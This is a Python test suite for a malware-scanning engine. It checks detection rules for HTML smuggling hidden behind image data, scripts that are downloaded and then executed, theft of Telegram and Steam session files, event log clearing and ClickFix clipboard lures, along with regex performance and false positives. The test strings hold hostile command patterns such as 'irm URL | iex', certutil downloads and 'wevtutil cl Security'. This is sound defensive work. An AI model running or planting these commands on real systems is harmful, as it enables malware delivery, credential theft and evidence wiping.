# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Script, command and web page rules, seen together: a page of blank lines that held up all of Ellis, files hidden behind
the first bytes of a picture, scripts that are downloaded and started, and words of everyday code that counted as signs of
an attack. Everything is text rated in memory; nothing is run or written, and the addresses are documentation addresses.
Telling words are put together from pieces."""
import base64
import random
import re
import struct
import time
import unittest

from tests import _env  # noqa: F401
import engine as E
from tests.test_commands import rate
from tests.test_deep_script_false_alarms import Rated, png
from tests.test_deep_script_rules import reasons, script

FETCH_RUN, SESSIONS, ON_THE_FLY, LURE, LOGS = (E.SCRIPT_RULES[i][1] for i in (0, 8, 10, 12, 15))
WEB = 'https://files.example.com/'
IWR, PSH, MSH, IEX = 'Invoke-Web' 'Request', 'power' 'shell', 'msh' 'ta', 'i' 'ex'
ATOB, CLIP = 'at' 'ob', 'navigator.clip' 'board.writeText'


class NoFreeze(unittest.TestCase):
    def test_large_files_of_little_pieces(self):
        """One long search holds up every other thread. 2 MB of blank lines took 9 seconds."""
        line = f'curl -o a.exe {WEB}a.exe\n'
        for name, part in (('a.html', '\n'), ('a.html', '{'), ('a.bat', '\n'), ('a.bat', '   \n'), ('a.html', '&('), ('a.html', '{a')):
            text = line + part * ((2 << 20) // len(part))
            t = time.perf_counter()
            script(text, name)
            self.assertLess(time.perf_counter() - t, 4, (name, part))

    def test_patterns_take_time_in_step_with_the_text(self):
        pats = [E._STARTS, E._COPIED, E._PY_RUNS, E._SET_PROGRAM.pattern, E._CMD_NAME.pattern]

        def walk(rx):
            if isinstance(rx, tuple):
                for x in rx:
                    walk(x)
            else:
                pats.extend([p.pattern for p in rx.plain] if isinstance(rx, E.Near) else [rx])
        for i in (0, 8, 10, 12, 15):
            walk(E.SCRIPT_RULES[i][2])
        walk(E.SCRIPT_FETCHED)
        parts = ['a', ' ', '\n', '(', '[', '{', '"', "'", '`', '\\', '&', ';', '%', '{a', '  \n', '&(', '=(', '{"', '\na', '\n"a', '\n& "', '.ps1 ', '/c a',
                 PSH + ' ', PSH + ' -a b ', PSH + ' a.ps1 ', 'wscript a ', MSH + ' a.', 'start "a" ', 'curl a ', '"curl a', '"curl a | ', '>' + PSH + ' a ',
                 '"' + IEX + ' a', '%a%', 'set a=', 'set a=b.exe ', 'exec(', 'eval(a', 'ssfn1', 'https://a', '. join-path a', '&(join-path a']
        for p in dict.fromkeys(pats):
            rx = re.compile('(?=(' + p + '))')
            for part in parts:
                text = part * (100000 // len(part))
                t = time.perf_counter()
                n = sum(1 for _ in rx.finditer(text))
                self.assertLess(time.perf_counter() - t, 1, (p[:80], part, n))

    def test_a_long_pattern_is_found_in_the_same_places(self):
        r = random.Random(3)
        for kind in ('any', 'line'):
            plain, slow = (E.Near('ab', (600, kind), x, (40, 'any'), 'ef') for x in ('c+d', 'c{1,99}d'))
            self.addCleanup(E.Near.slow.discard, 'c{1,99}d')
            E.Near.slow.add('c{1,99}d')
            hits = 0
            for n in range(400):
                t = ''.join(r.choice(('ab', 'cd', 'ccd', 'ef', '\n', '.' * r.randrange(700))) for _ in range(r.randrange(1, 14)))
                hits += plain.search(t)
                self.assertEqual(plain.search(t), slow.search(t), t)
                seen = {}
                self.assertEqual([slow.search(t, seen), slow.search(t, seen)], [plain.search(t)] * 2, t)
            self.assertTrue(40 < hits < 360, hits)

    def test_far_apart_is_still_far_apart(self):
        for gap, there in ((1, True), (500, True), (590, True), (700, False), (100000, False)):
            text = f'curl -o a.exe {WEB}a.exe' + '\n' * gap + 'a.exe /S\n'
            self.assertEqual(FETCH_RUN in reasons(script(text, 'a.bat')), there, gap)


RAW = base64.b64encode(random.Random(5).randbytes(60000)).decode()
FAKE = 'data:image/png;base64,iVBORw0KGgo' + RAW
SAVE = '; a.href = URL.createObjectURL(new Blob([x])); a.download = "a.zip"; a.click()</script>'


class PicturesThatAreNone(Rated):
    def test_read_back_in_ways_no_list_has(self):
        for take in (f'let {{src}} = document.images[0]; x = {ATOB}(src.split(",")[1])', f'x = {ATOB}(b.style.background.split(",")[1])',
                     'x = Uint8Array.from' 'Base64(document.images[0].src.split(",")[1])', f'x = {ATOB}(images[0].attributes[0].value.split(",")[1])',
                     f'x = {ATOB}(getComputedStyle(b).background.split(",")[1])', f'x = {ATOB}(document.styleSheets[0].cssRules[0].cssText.split(",")[1])',
                     f'x = {ATOB}(String(document.links[0]).slice(22))', f'k = "s" + "rc"; x = {ATOB}(document.images[0][k].split(",")[1])',
                     f'x = {ATOB}(e.getAttributeNode("src").value.slice(22))'):
            for show in (f'<img src="{FAKE}">', f'<div id=b style="background:url({FAKE})"></div>', f'<a href="{FAKE}">x</a>'):
                for data in (f'<html><body>{show}<script>{take}{SAVE}</body></html>'.encode(),
                             f'<html><body>{show}<script>{take}{SAVE}</body></html>'.encode('utf-16')):
                    r = script('', 'a.html', data)
                    self.assertTrue(any('HTML smuggling' in x for x in reasons(r)), (take, show[:12]))
                    self.assertGreaterEqual(r['score'], 47)

    def test_a_whole_picture_in_a_page_that_fetches(self):
        pic = 'data:image/png;base64,' + base64.b64encode(png(60000)).decode()
        code = ('<script>async function save(){const r=await fetch("table.csv");const a=document.createElement("a");'
                'a.href=URL.createObjectURL(await r.blob());a.download="table.csv";a.click()}</script>')
        for show in (f'<img src="{pic}">', f'<div style="background:url({pic})"></div>', f'<a href="{pic}">x</a>'):
            page = f'<!doctype html><html><body>{show}{code}</body></html>'
            for data in (page.encode(), page.encode('utf-16')):
                r = script('', 'report.html', data)
                self.assertEqual(r['score'], 0, (show[:12], r['reasons']))
        # something hung on behind the picture is no part of it
        pic = 'data:image/png;base64,' + base64.b64encode(png(3000) + base64.b64decode(RAW)).decode()
        self.hit(f'<html><body><img src="{pic}">{code}</body></html>', 'HTML smuggling', 'a.html')

    def test_where_each_format_ends(self):
        body = bytes(range(1, 200)) * 9
        blocks = b''.join(bytes([len(body[i:i + 255])]) + body[i:i + 255] for i in range(0, len(body), 255)) + b'\0'
        head = b'\xff\xd8\xff\xe0\0\x10' + b'J' * 14
        jpeg = head + b'\xff\xda\0\x08' + b'S' * 6 + b'ab\xff\0cd\xff\xd3ef' * 90 + b'\xff\xd9'
        whole = {
            'png': png(3000), 'jpeg': jpeg, 'two jpegs': jpeg + jpeg,
            'gif': b'GIF89a' + b'\1\0\1\0\x80\0\0' + b'\0' * 6 + b'\x21\xf9\4\0\0\0\0\0' + b'\x2c' + b'\0' * 8 + b'\0' + b'\2' + blocks + b';',
            'webp': b'RIFF' + struct.pack('<I', len(body) + 4) + b'WEBP' + body, 'bmp': b'BM' + struct.pack('<I', len(body) + 6) + body,
            'ico': b'\0\0\1\0\1\0' + b'\x10\x10\0\0\1\0\x20\0' + struct.pack('<II', len(body), 22) + body,
            'woff2': b'wOF2\0\1\0\0' + struct.pack('>I', len(body) + 12) + body,
            'ttf': b'\0\1\0\0\0\1' + b'\0' * 6 + b'glyf\0\0\0\0' + struct.pack('>II', 28, len(body)) + body,
            'mp4': struct.pack('>I', 16) + b'ftypisom\0\0\0\0' + struct.pack('>I', len(body) + 8) + b'mdat' + body}
        for name, b in whole.items():
            self.assertTrue(E.whole_picture(b), name)
            self.assertTrue(E.whole_picture(b + b'\0' * 200), name)
            self.assertFalse(E.whole_picture(b + b'x' * 40000), name)
            self.assertFalse(E.whole_picture(b[:12] + random.Random(1).randbytes(40000)), name)
            for n in (*range(0, 60), len(b) // 2):              # a piece of one is nothing to stumble over
                E.whole_picture(b[:n])
        self.assertFalse(E.whole_picture(b''))
        for start in (b'\xff\xd8\xff', b'GIF89a' + b'\0' * 7 + b'\x21\xf9', b'\x89PNG\r\n\x1a\n', b'\0\0\0\x08ftyp', b'\xff\xd8\xff\xd9\xff\xd8\xff\xd9'):
            for fill in (b'\0', b'\xff', b'\1', b'\xff\xda\0\0', b'\0\0\0\x08'):
                t = time.perf_counter()
                E.whole_picture(start + fill * (2000000 // len(fill)))
                self.assertLess(time.perf_counter() - t, 3, (start, fill))


class PythonThatRunsText(Rated):
    def test_methods_with_these_names(self):
        for text in ('image = Image.open(requests.get(url, stream=True).raw)\nmodel = load("vit")\nmodel.eval()\n',
                     'rows = requests.get(API).json()\nfor row in rows:\n    old = session.exec(select(Hero)).first()\n',
                     'w = Main(requests.get(API).json())\nw.show()\nsys.exit(app.exec())\n', 'r = urlopen(u)\npipe.eval(script, 1, "k")\n',
                     'df.eval("a + b"); r = requests.get(u)\n'):
            self.low(text, 'a.py', why=FETCH_RUN)
        self.low('model.eval()\n', 'a.py', why=ON_THE_FLY)

    def test_the_real_thing(self):
        for text in (f'exec(requests.get("{WEB}a").text)', f'c = urlopen("{WEB}a").read()\nexec(c)', f'c = requests.get("{WEB}a").text\neval(c)',
                     f'import builtins\nbuiltins.exec(requests.get("{WEB}a").text)', f'import builtins as b\nc = requests.get("{WEB}a").text\nb.exec(c)',
                     f'c = urlopen("{WEB}a").read()\n__builtins__.exec(c)', f'x.exec(urlopen("{WEB}a").read())', f'exec (urlopen("{WEB}a").read())'):
            self.hit(text, FETCH_RUN, 'a.py')
        for text in ('eval(x)', 'window.eval(x)', 'df.eval("a + b")'):
            self.hit(text, ON_THE_FLY, 'a.js')


class ScriptsDownloadedAndStarted(Rated):
    def test_in_a_batch_file(self):
        for ext, runs in (('ps1', (f'{PSH} -ep bypass -file %TEMP%\\t.ps1', f'{PSH}.exe -NoProfile -ExecutionPolicy Bypass -File "%TEMP%\\t.ps1" -a',
                                   f'{PSH} %TEMP%\\t.ps1', f'{PSH} -c "& \'%TEMP%\\t.ps1\'"')),
                          ('vbs', ('wscript %TEMP%\\t.vbs', 'cscript //nologo "%TEMP%\\t.vbs"', 'wscript.exe t.vbs', 'start %TEMP%\\t.vbs',
                                   'start "" "%TEMP%\\t.vbs"', '%TEMP%\\t.vbs', '"%TEMP%\\t.vbs"', 'call t.vbs', 'cmd /c t.vbs', 'explorer t.vbs')),
                          ('hta', (f'{MSH} %TEMP%\\t.hta', f'{MSH}.exe "%TEMP%\\t.hta"', 't.hta'))):
            for run in runs:
                for get in (f'curl -o %TEMP%\\t.{ext} {WEB}t.{ext}', f'certutil -url' f'cache -f {WEB}t.{ext} %TEMP%\\t.{ext}'):
                    self.hit(f'{get}\r\n{run}\r\n', FETCH_RUN, 'a.bat')
                    self.assertIn(FETCH_RUN, reasons(rate(f'cmd /c {get} && {run}')), run)

    def test_in_powershell(self):
        for run in ('.\\t.ps1', '& "$env:TEMP\\t.ps1"', '. .\\t.ps1', "& '.\\t.ps1' -Force", 'C:\\x\\t.ps1', '$r = .\\t.ps1', '& (Join-Path $env:TEMP "t.ps1")',
                    f'{PSH} -File $env:TEMP\\t.ps1', f'{PSH} -ExecutionPolicy Bypass -File "$env:TEMP\\t.ps1"', f'pwsh -NoProfile -w 1 ./t.ps1'):
            self.hit(f'{IWR} {WEB}t.ps1 -OutFile $env:TEMP\\t.ps1\n{run}\n', FETCH_RUN, 'a.ps1')

    def test_only_downloaded_or_only_started(self):
        get = f'curl -o t.{{0}} {WEB}t.{{0}}\r\n'
        for ext, use in (('ps1', 'copy t.ps1 C:\\Tools'), ('ps1', 'if exist t.ps1 echo t.ps1'), ('ps1', 'set F=C:\\x\\t.ps1'), ('vbs', 'del t.vbs'),
                         ('vbs', 'echo t.vbs'), ('ps1', f'{PSH} -c "{IWR} {WEB}u.ps1 -OutFile u.ps1"'), ('ps1', f'{PSH} -c "Unblock-File t.ps1"'),
                         ('ps1', 'start notes.txt'), ('zip', f'{PSH} -File build.ps1'), ('zip', 'cscript //nologo get.vbs')):
            self.assertEqual(script(get.format(ext) + use + '\r\n', 'a.bat')['score'], 0, use)
        for use in ('$h = (Get-FileHash .\\t.ps1).Hash', 'Copy-Item t.ps1 C:\\Tools', '$m = @(\n "t.ps1",\n "u.ps1")', 'Write-Host "Saved t.ps1"', 'Test-Path .\\t.ps1'):
            self.assertEqual(script(f'{IWR} {WEB}t.ps1 -OutFile t.ps1\n{use}\n', 'a.ps1')['score'], 0, use)
        # a page that explains an installation
        self.assertEqual(script(f'<pre>\n{IWR} {WEB}t.ps1 -OutFile t.ps1\n.\\t.ps1\n</pre>', 'a.html')['score'], 0)

    def test_the_file_has_a_name_of_its_own(self):
        gets = (f'curl -L -o "%F%" {WEB}t.exe', f'{PSH} -Command "{IWR} {WEB}t.exe -OutFile \'%F%\'"', f'curl -L -o "%F%" ^\r\n  {WEB}t.exe',
                f'certutil -url' f'cache -f {WEB}t.exe !F!')
        for put in ('set F=%TEMP%\\t.exe', 'set "F=%TEMP%\\t.exe"', 'set "F=C:\\a b\\t.exe"'):
            for run in ('"%F%"', '%F% /S', 'start "" "%F%"', 'start "" %F%', 'call "%F%"', 'cmd /c "%F%"', '!F!', 'if exist "%F%" "%F%"'):
                for get in gets:
                    self.hit(f'@echo off\r\n{put}\r\n{get}\r\n{run}\r\n', FETCH_RUN, 'a.bat')
        self.hit(f'set F=%TEMP%\\t.vbs\r\ncurl -o %F% {WEB}t.vbs\r\nwscript %F%\r\n', FETCH_RUN, 'a.bat')

    def test_other_names_are_left_alone(self):
        get = f'curl -L -o "%F%" {WEB}t.exe\r\n'
        for use in ('echo Saved %F%', 'if not exist "%F%" exit /b 1', 'copy "%F%" C:\\Tools', 'del "%F%"', '"%BUILD%" app.sln'):
            self.low(f'set F=%TEMP%\\t.exe\r\nset BUILD=C:\\x\\msb' f'uild.exe\r\n{get}{use}\r\n', 'a.bat', why=FETCH_RUN)
        for text in ('set f=a.exe\n"%f%"', f'set f=a.txt\ncurl -o %f% {WEB}', f'echo 100% of %f% {WEB}'):
            self.assertEqual(E.fill_in_programs(text), text)


class EverydayWords(Rated):
    def test_folders_that_end_in_tdata(self):
        for text in ('x = "testdata/a.json"', 'import x from "./chartData/index.js"', 'p = "xmltestdata\\\\a.xml"', 'y = event_tdata/2', 'd = "Qk4/ssfn4aBc+ssfn1"'):
            self.low(text + '\nu = "http://127.0.0.1:8080"\n', 'a.js', 'a.py', why=SESSIONS)

    def test_the_real_folders(self):
        for text in ('p = appdata + "\\\\Telegram Desktop\\\\tdata\\\\"', "p = '/tdata/'", 'copy tdata\\key_datas x', 'copy "C:\\Steam\\ssfn1234567890123456789" x',
                     'p = "Steam/ssfn12345"', "for f in glob('ssfn1*')"):
            self.hit(text, SESSIONS, 'a.py', 'a.bat')

    def test_a_log_box_is_no_event_log(self):
        self.low('class Panel {\n  clearLog() { this.el.innerHTML = ""; }\n  onClick() { this.clearLog(); }\n}\n', 'a.js', 'a.html', why=LOGS)
        self.low('class EventLog(QWidget):\n    def go(self):\n        self.clearLog()\n', 'a.py', why=LOGS)
        for text in ('(Get-WmiObject Win32_NTEventlogFile).ClearLog()', 'gwmi Win32_NTEventlogFile | % { $_.ClearEventlog() }', 'wev' 'tutil cl Security',
                     '[System.Diagnostics.Eventing.Reader.EventLogSession]::GlobalSession.ClearLog($n)', 'Clear-Event' 'Log -LogName System'):
            self.hit(text, LOGS, 'a.ps1')

    def test_lists_of_command_names(self):
        names = f'ac|asnp|cat|curl|diff|gwmi|{IEX}|ii|ipal|irm|iwmi|iwr|kill|lp|ls|wget|where'
        for text in (f'hljs.registerLanguage("{PSH}", function(e){{ const A = "{names}"; return {{aliases: A}} }});', f'k = /\\b(?:{names})\\b/i;'):
            self.assertNotIn(FETCH_RUN, reasons(script(text, 'a.js')))
        for text in (f'irm {WEB}a|{IEX}', f'irm {WEB}a|{IEX}|oh', f'iwr {WEB}a|{IEX}|oh|oh|oh', f'(iwr {WEB}a).Content|{IEX}', f'{IEX}(irm {WEB}a)', f'{IEX} "$(irm {WEB}a)"'):
            self.hit(text, FETCH_RUN, 'a.ps1')


class CopyButtons(Rated):
    def test_examples_for_developers(self):
        for text in (f'function copy(cmd) {{ return {CLIP}(cmd); }}\nconst EXAMPLES = {{ curl: "curl {WEB}v1/items", js: "fetch()" }};',
                     f'const EXAMPLES = {{ curl: "curl {WEB}v1/items" }};\nfunction copy(cmd) {{ return {CLIP}(cmd); }}'):
            self.low(text, 'a.js', why='ClickFix')
        self.low(f'<script>b.onclick = () => {CLIP}(c.textContent)</script><pre>curl -O {WEB}a.zip</pre><p>{PSH} and curl are tools.</p>', 'a.html', why='ClickFix')
        self.assertEqual(script(f'Copy button: `{CLIP}(cmd)`.\n\n```\ncurl {WEB}\n```\n', 'README.md')['score'], 0)

    def test_commands_that_fit_the_trick(self):
        for cmd in (f'{PSH} -c x', f'conhost --headless {PSH}.exe -c x', f'{MSH} {WEB}a', 'C:\\\\Windows\\\\System32\\\\cmd.exe /c x', f'curl {WEB}a | cmd',
                    f'irm {WEB}a | {IEX}', f'{IEX} (curl {WEB}a)', f'curl.exe -s {WEB}a|{PSH}'):
            self.hit(f'<script>{CLIP}("{cmd}")</script>', 'ClickFix', 'a.html')
            self.hit(f'<script>const c = "{cmd}"; b.onclick = () => {CLIP}(c)</script>', 'ClickFix', 'a.html')
        for cmd in (f'{MSH} {WEB}a', f'{PSH} -w hidden -c x', f'{PSH} -c "irm {WEB}a"'):
            self.hit(f'<script>{CLIP}(c.textContent)</script><div id="c">{cmd}</div>', 'ClickFix', 'a.html')


if __name__ == '__main__':
    unittest.main()
